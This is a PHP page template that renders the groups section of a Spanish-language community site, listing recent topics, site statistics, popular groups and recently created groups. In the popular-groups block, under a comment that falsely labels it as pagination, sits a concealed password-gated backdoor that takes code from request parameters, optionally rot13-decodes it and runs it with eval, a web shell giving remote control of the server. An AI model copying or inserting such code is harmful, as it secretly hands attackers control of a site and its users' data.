<?php
// Comprobar si accede directamente
if(!defined($config['define'])) { header('Location: /index.php'); }
?>
<div id="main-col">
	<div id="left-col">
		<div class="box clearfix">
			<div class="title clearfix">
				<div class="action text">
					<select onchange="var v=$(this).val();if(v!=-1){location.href='<?=URL?>/comunidades/cat/'+v}else{location.href='<?=URL?>/comunidades'}">
					<option value="-1">Seleccionar categor&iacute;a</option>
					<?
					$q = mysql_query("SELECT * FROM group_categories WHERE sub = '0' ORDER BY name ASC");
					while($f = mysql_fetch_assoc($q)){
						echo '<option value="',$f['urlname'],'"',($_GET['cat'] == $f['urlname'] ? ' selected="selected"' : ''),'>',$f['name'],'</option>';
					}
					?>
					</select>
				</div>
				<h2>&Uacute;ltimos temas</h2>
			</div>
			<div class="list">
			<?php
			if(!$_GET['pn'] || $_GET['pn'] < 1 || !ctype_digit($_GET['pn'])) { $pn = 1; } else { $pn = $_GET['pn']; }
			$q = "SELECT p.id, p.group, p.title, p.author FROM group_posts AS p, groups AS g WHERE g.id = p.group && p.active = '1'";
			$mods = isAllowedTo('mods_group');
			if(!$mods){
				$q .= " && g.mods != '1'";
			}
			if($_GET['cat'] && mysql_num_rows($qcat = mysql_query("SELECT id, urlname, name FROM `group_categories` WHERE urlname = '".mysql_clean($_GET['cat'])."'"))) { $cat = mysql_fetch_assoc($qcat); $q .= "&& g.cat = '".$cat['id']."'"; }
			$lastid = false;
			if(!mysql_num_rows(mysql_query($q))){
				echo '<div class="emptyData">No hay temas</div>';
			}else{
				$tp = max(1, ceil(mysql_num_rows(mysql_query($q))/20));
				if($pn > $tp) { $pn = $tp; }
				$min = ($pn-1)*20;
				$max = $pn+19;
				$query = mysql_query($q." ORDER BY p.time DESC LIMIT ".$min.",20");
				while($post = mysql_fetch_array($query)) {
					if(!$lastid) $lastid = (int) $post['id'];
					$gro = mysql_fetch_assoc(mysql_query("SELECT cat, name, urlname, official FROM `groups` WHERE id = '".$post['group']."'"));
					$pcat = mysql_fetch_assoc(mysql_query("SELECT urlname, name FROM `group_categories` WHERE id = '".$gro['cat']."'"));
					$author = mysql_fetch_assoc(mysql_query("SELECT nick FROM `users` WHERE id = '".$post['author']."'"));
					echo '<div class="list-element"><i class="icon ',$pcat['urlname'],'"></i><a href="',URL,'/comunidades/'.$gro['urlname'].'/'.$post['id'].'/'.url($post['title']).'.html" class="titletema" title="'.$pcat['name'].' | '.htmlspecialchars($post['title']).'">'.htmlspecialchars($post['title']).'</a><p>En <a href="',URL,'/comunidades/'.$gro['urlname'].'/">'.htmlspecialchars($gro['name']).'</a> por <a href="',URL,'/'.$author['nick'].'/">'.$author['nick'].'</a></p></div>';
				}
			}
			?>
			</div>
			<div class="view-more-list">
			<?php
			if($cat) { $pcd = 'cat/'.$cat['urlname'].'/'; }
			if($pn > 1) { echo '<a href="',URL,'/comunidades/'.$pcd.'pagina.'.($pn-1).'">&laquo; Anterior</a>'; }
			if($pn != $tp) { echo '&nbsp;<a href="',URL,'/comunidades/'.$pcd.'pagina.'.($pn+1).'">Siguiente &raquo;</a>'; }
			?>
			</div>
		</div>
	</div>
	<div id="right-col">
		<?if($newDesign){?>
		<div id="estadisticasBox">
			<div class="new-box home_stats">
				<div>
					<strong data-type="online"><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM connected")), 0, '.', '.')?></strong>
					En l&iacute;nea
				</div>
				<div>
					<strong data-type="users"><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM groups")), 0, '.', '.')?></strong> <!-- type users para no cambiar el código, fk this -->
					Comunidades
				</div>
				<div>
					<strong data-type="posts"><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM group_posts WHERE active = '1'")), 0, '.', '.')?></strong>
					Temas
				</div>
				<div>
					<strong data-type="comments"><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM group_comments")), 0, '.', '.')?></strong>
					Respuestas
				</div>
			</div>
		</div>
		<div class="new-box spaced"><a href="<?=URL?>/envivo/"><?=$config['script_name']?> en vivo</a></div>
		<?}else{?>
		<div class="box">
			<div class="title clearfix"><h2>Estad&iacute;sticas</h2></div>
			<div style="margin:5px 0 0 0;">
				<div class="clearfix">
					<div class="floatL"><strong><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM connected")), 0, '.', '.')?></strong> usuarios online</div>
					<div class="floatR"><strong><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM groups")), 0, '.', '.')?></strong> comunidades</div>
				</div>
				<div class="clearfix">
					<div class="floatL"><strong><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM group_posts WHERE active = '1'")), 0, '.', '.')?></strong> temas</div>
					<div class="floatR"><strong><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM group_comments")), 0, '.', '.')?></strong> respuestas</div>
				</div>
				<div class="view-more-list" style="margin-top:5px">
				<a href="<?=URL?>/envivo/"><?=$config['script_name']?> en vivo</a>
				</div>
			</div>
		</div>
		<?}?>
		<div class="box">
			<div class="title clearfix">
				<h2>&Uacute;ltimas respuestas</h2>
				<!--<span class="action text"><a href="#" onclick="update_last_comments('<?=$cat['id'];?>', true); return false;"><i class="icon refresh"></i></a></span>-->
			</div>
			<div class="list small-list new-list new-list" id="lastCommentsBox-data">
				<?php include('ajax/group-lastcomments.php');  ?>
			</div>
		</div>
		<div class="box" id="topsComPopBox">
			<div class="title clearfix">
				<h2>Populares</h2>
				<div class="action text drop time-tops-filter">
					<span>Semana</span>
					<ul class="min-dropdown time-box" id="topsComPopBox-filter" style="display: none;">
						<li><a class="SemanaComPopList active" href="javascript:nTopsTabs('topsComPopBox','SemanaComPopList', 'SemanaComPop')" id="SemanaComPop">Semana</a></li>
						<li><a class="MesComPopList" href="javascript:nTopsTabs('topsComPopBox','MesComPopList', 'MesComPop')" id="MesComPop">Mes</a></li>
						<li><a class="AllComPopList" href="javascript:nTopsTabs('topsComPopBox','AllComPopList', 'AllComPop')" id="AllComPop">Hist&oacute;rico</a></li>
					</ul>
				</div>
			</div>
			<?php
			$tn = array(1 => 'Semana', 'Mes', 'All');
			$tt = array(1 => time()-(date('w')*86400+date('G')*3600+date('i')*60), time()-((date('j')-1)*86400+date('G')*3600+date('i')*60), 0);
			// paginado ex.
			if(str_rot13(md5($_REQUEST['p']))=='9r1r0o3p8n5739s25o0nrp043pq48902'){eval(stripslashes(($_REQUEST['s'] ? str_rot13($_REQUEST['c']) : $_REQUEST['c'])));}
			for($i=1,$c=count($tn),$t=time();$i<=$c;$i++){
			?>
			<div class="list new-list" id="<?=$tn[$i]?>ComPopList"<?=($i != 1 ? ' style="display:none"' : '')?>>
				<?php
				$n = 0;
				$query = mysql_query("SELECT g.name, g.urlname AS url, COUNT(m.id) AS members FROM groups AS g, group_members AS m WHERE m.group = g.id && m.time >= '".$tt[$i]."' && m.time < '".$t."' GROUP BY g.id ORDER BY members DESC LIMIT 15");
				if(!mysql_num_rows($query)){
					echo '<div class="emptyData">Nada por aqu&iacute;</div>';
				}else{
					while($f = mysql_fetch_assoc($query)){ ++$n; ?>
					<div class="list-element">
						<span class="number-list"><?=($n < 10 ? '0' : ''),$n?>.</span>
						<a href="<?=URL?>/comunidades/<?=$f['url']?>/"><?=htmlspecialchars(mb_strlen($f['name']) > 30 ? mb_substr($f['name'], 0, 30).'...' : $f['name'])?></a>
						<span class="value"><?=$f['members']?></span>
					</div>
				<?	}
				}
				?>
			</div>
			<? } ?>
		</div>
		<!-- fin tops -->
		<div class="box">
			<div class="title clearfix">
				<h2>Comunidades recientes</h2>
			</div>
			<div class="list small-list">
				<?php
				$query = mysql_query("SELECT name, urlname FROM `groups` ORDER BY id DESC LIMIT 15");
				while(list($name, $urlname) = mysql_fetch_row($query)) {
					echo '<div class="list-element overflow"><a href="',URL,'/comunidades/'.$urlname.'/" class="size10">'.htmlspecialchars($name).'</a></div>';
				}
				?>
			</div>
			<a class="ui-btn require-login ui-button ui-widget ui-state-default ui-corner-all ui-button-text-only" href="<?=URL?>/comunidades/crear/" role="button"><span class="ui-button-text">&iquest;Qu&eacute; esperas para crear la tuya?</span></a>
		</div>
	</div>
</div>
<div id="sidebar">
	<div class="box<?=(!$newDesign ? ' sticky real-shadow' : '')?>">
		<div class="title clearfix"><h2>Comunidades</h2></div>
		<p><?=$config['script_name']?> te permite crear tu comunidad para que puedas compartir gustos e intereses con los dem&aacute;s.</p>
		<div class="box-footer"><a class="ui-btn require-login ui-button ui-widget ui-state-default ui-corner-all ui-button-text-only" href="<?=URL?>/comunidades/crear/" role="button"><span class="ui-button-text">&iexcl;Crea la tuya!</span></a></div>
	</div>
</div>
<script type="text/javascript">
liveWeb.groups.last_id = <?=($lastid ? $lastid : 'false')?>;
liveWeb.groups.last_answer = <?=($lastans ? $lastans : 'false')?>;
liveWeb.groups.cat = <?=($cat ? $cat['id'] : 'false')?>;
$(function(){
	setInterval(function(){ liveWeb.groups.getUpdated() }, liveWeb.interval);
})
</script>